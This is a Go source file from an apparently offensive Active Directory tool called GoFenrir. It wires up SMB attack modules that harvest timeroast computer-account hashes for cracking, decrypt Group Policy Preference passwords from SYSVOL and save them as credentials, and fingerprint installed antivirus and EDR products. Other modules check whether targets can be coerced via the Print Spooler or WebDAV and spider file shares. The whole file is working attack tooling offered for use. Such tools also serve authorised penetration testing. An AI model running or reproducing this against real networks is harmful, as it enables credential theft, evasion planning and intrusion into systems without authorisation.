package root

import (
	"fmt"
	"strconv"
	"strings"
	"time"

	"github.com/0xbbuddha/GoFenrir/core"
	"github.com/0xbbuddha/GoFenrir/core/db"
	smbcoerce "github.com/0xbbuddha/GoFenrir/modules/smb/coerce"
	smbcreds "github.com/0xbbuddha/GoFenrir/modules/smb/credentials"
	smbenum "github.com/0xbbuddha/GoFenrir/modules/smb/enumeration"
	smbspider "github.com/0xbbuddha/GoFenrir/modules/smb/spider"
	"github.com/0xbbuddha/GoFenrir/modules/sntp"
	"github.com/0xbbuddha/GoFenrir/protocols/smb"
)

// smbModule is a named capability run with -M <name> on the smb command,
// reserved for things that are not plain built-in flags. The handler gets the
// authenticated SMB session (nil if auth failed) and the target host; modules
// that act over their own transport, like timeroast, ignore the session.
type smbModule struct {
	name string
	desc string
	run  func(out *core.OutputBuffer, session *smb.Session, host string)
}

var smbModuleRegistry = []smbModule{
	{"timeroast", "Collect crackable computer-account hashes over SNTP (no creds)", modTimeroast},
	{"spooler", "Check whether the Print Spooler is reachable (PrinterBug coercion target)", modSpooler},
	{"webdav", "Check whether the WebClient service is running (WebDAV coercion target)", modWebDAV},
	{"enum_av", "Detect installed AV/EDR by matching services against known signatures", modEnumAV},
	{"gpp_password", "Find GPP cpasswords in SYSVOL and decrypt them", modGPP},
	{"spider_plus", "Recursively list files on shares (--spider <share>, default all readable)", modSpiderPlus},
}

func listSMBModules() {
	fmt.Printf("%s%ssmb modules%s (run with -M <name>[,<name>...]):\n", blue, bold, reset)
	for _, m := range smbModuleRegistry {
		fmt.Printf("  %s%-12s%s %s\n", cyan, m.name, reset, m.desc)
	}
}

// selectSMBModules resolves -M names to modules, erroring on an unknown name.
func selectSMBModules(names []string) ([]smbModule, error) {
	byName := make(map[string]smbModule, len(smbModuleRegistry))
	for _, m := range smbModuleRegistry {
		byName[m.name] = m
	}
	var selected []smbModule
	for _, n := range names {
		m, ok := byName[n]
		if !ok {
			return nil, fmt.Errorf("unknown module %q (use -L to list modules)", n)
		}
		selected = append(selected, m)
	}
	return selected, nil
}

// parseRIDs expands a spec like "1-5000" or "500,1000-1100,1337" into a RID
// list. Ranges are inclusive; whitespace is ignored.
func parseRIDs(spec string) ([]uint32, error) {
	var out []uint32
	for _, part := range strings.Split(spec, ",") {
		part = strings.TrimSpace(part)
		if part == "" {
			continue
		}
		if lo, hi, ok := strings.Cut(part, "-"); ok {
			a, err1 := strconv.ParseUint(strings.TrimSpace(lo), 10, 32)
			b, err2 := strconv.ParseUint(strings.TrimSpace(hi), 10, 32)
			if err1 != nil || err2 != nil || a > b {
				return nil, fmt.Errorf("invalid RID range %q", part)
			}
			for r := a; r <= b; r++ {
				out = append(out, uint32(r))
			}
		} else {
			v, err := strconv.ParseUint(part, 10, 32)
			if err != nil {
				return nil, fmt.Errorf("invalid RID %q", part)
			}
			out = append(out, uint32(v))
		}
	}
	if len(out) == 0 {
		return nil, fmt.Errorf("no RIDs to query")
	}
	return out, nil
}

func modSpooler(out *core.OutputBuffer, session *smb.Session, host string) {
	if session == nil {
		out.Failure("[spooler] no SMB session (authentication failed)")
		return
	}
	up, err := smbcoerce.CheckSpooler(session)
	if err != nil {
		out.Failure(fmt.Sprintf("[spooler] %s", core.FriendlyError(err)))
		return
	}
	if up {
		out.Success("[spooler] Print Spooler is reachable (PrinterBug coercion likely possible)")
	} else {
		out.Failure("[spooler] Print Spooler not reachable (disabled or access denied)")
	}
}

func modSpiderPlus(out *core.OutputBuffer, session *smb.Session, host string) {
	if session == nil {
		out.Failure("[spider_plus] no SMB session (authentication failed)")
		return
	}
	share := smbSpider
	if share == "" {
		share = "all"
	}
	files, err := smbspider.Spider(session, smbspider.Options{Share: share, Depth: smbSpiderDepth, Filter: smbSpiderFilter})
	if err != nil {
		out.Failure(fmt.Sprintf("[spider_plus] %s", core.FriendlyError(err)))
		return
	}
	shareLabel := share
	if smbSpiderFilter != "" {
		shareLabel = fmt.Sprintf("%s (filter: %s)", share, smbSpiderFilter)
	}
	out.Section(fmt.Sprintf("Spider %s", shareLabel), len(files))
	for i, f := range files {
		label := fmt.Sprintf("[%s] %s", f.Share, f.Path)
		if f.Size > 0 {
			label += fmt.Sprintf(" (%s)", fmtSize(f.Size))
		}
		out.TreeEntryColored(label, core.ColorGreen, i == len(files)-1)
	}
	if len(files) == 0 {
		out.TreeEntry("No matching files found", true)
	}
}

func modGPP(out *core.OutputBuffer, session *smb.Session, host string) {
	cs, _ := core.ParseCredentials(smbUsername, smbPassword, smbHash, false)
	if len(cs) == 0 {
		out.Failure("[gpp_password] credentials required (-u with -p or -H)")
		return
	}
	c := cs[0]
	if smbKerberos && c.Password == "" && c.Hash == "" {
		// GPP search uses a separate NTLM SMB client, not the Kerberos session.
		out.Failure("[gpp_password] not supported with Kerberos (ccache); provide -p or -H")
		return
	}
	entries, err := smbcreds.FindGPPPasswords(host, smbPort, smbDomain, c.Username, c.Password, c.Hash)
	if err != nil {
		out.Failure(fmt.Sprintf("[gpp_password] %s", core.FriendlyError(err)))
		return
	}
	if len(entries) == 0 {
		out.Section("GPP Passwords", 0)
		out.TreeEntry("No cpassword found in SYSVOL", true)
		return
	}
	out.Section("GPP Passwords", len(entries))
	for i, e := range entries {
		last := i == len(entries)-1
		label := e.UserName
		if label == "" {
			label = e.RunAs
		}
		if label == "" {
			label = "(unknown)"
		}
		out.TreeEntryColored(label, core.ColorRed, last)
		if e.NewName != "" {
			out.TreeDetail("NewName", e.NewName, false)
		}
		out.TreeDetail("CPassword", e.CPassword, false)
		out.TreeDetail("Password", e.Password, false)
		out.TreeDetail("File", e.FilePath, true)
		if e.Password != "" && label != "(unknown)" {
			db.AddCred(db.Cred{Domain: smbDomain, Username: label, Secret: e.Password, IsHash: false})
		}
	}
}

func modEnumAV(out *core.OutputBuffer, session *smb.Session, host string) {
	if session == nil {
		out.Failure("[enum_av] no SMB session (authentication failed)")
		return
	}
	avs, err := smbenum.DetectAV(session)
	if err != nil {
		out.Failure(fmt.Sprintf("[enum_av] %s", core.FriendlyError(err)))
		return
	}
	out.Section("AV/EDR", len(avs))
	for i, h := range avs {
		out.TreeEntryColored(fmt.Sprintf("%s (%s)", h.Product, h.Status()), core.ColorRed, i == len(avs)-1)
	}
}

func modWebDAV(out *core.OutputBuffer, session *smb.Session, host string) {
	if session == nil {
		out.Failure("[webdav] no SMB session (authentication failed)")
		return
	}
	up, err := smbcoerce.CheckWebDAV(session)
	if err != nil {
		out.Failure(fmt.Sprintf("[webdav] %s", core.FriendlyError(err)))
		return
	}
	if up {
		out.Success("[webdav] WebClient service is running (WebDAV coercion possible)")
	} else {
		out.Failure("[webdav] WebClient service not running")
	}
}

func modTimeroast(out *core.OutputBuffer, session *smb.Session, host string) {
	rids, err := parseRIDs(smbTimeroastRIDs)
	if err != nil {
		out.Failure(fmt.Sprintf("[timeroast] %s", err.Error()))
		return
	}
	// SNTP is UDP/123 and unauthenticated; pacing is a fixed 5ms, the global
	// --timeout is the idle wait before concluding no more replies will come.
	results, err := sntp.Roast(host, 123, rids, smbTimeroastOld, 5*time.Millisecond, time.Duration(Timeout)*time.Second)
	if err != nil {
		out.Failure(fmt.Sprintf("[timeroast] %s", core.FriendlyError(err)))
		return
	}
	out.Section("Timeroast hashes (hashcat -m 31300)", len(results))
	var lines []string
	for i, r := range results {
		out.TreeEntryColored(r.Hash, core.ColorRed, i == len(results)-1)
		lines = append(lines, r.Hash)
	}
	if smbTimeroastOut != "" && len(lines) > 0 {
		if err := core.AppendLinesToFile(smbTimeroastOut, lines); err != nil {
			out.Failure(fmt.Sprintf("[timeroast] write: %s", err.Error()))
		} else {
			out.Success(fmt.Sprintf("[timeroast] wrote %d hash(es) to %s", len(lines), smbTimeroastOut))
		}
	}
}
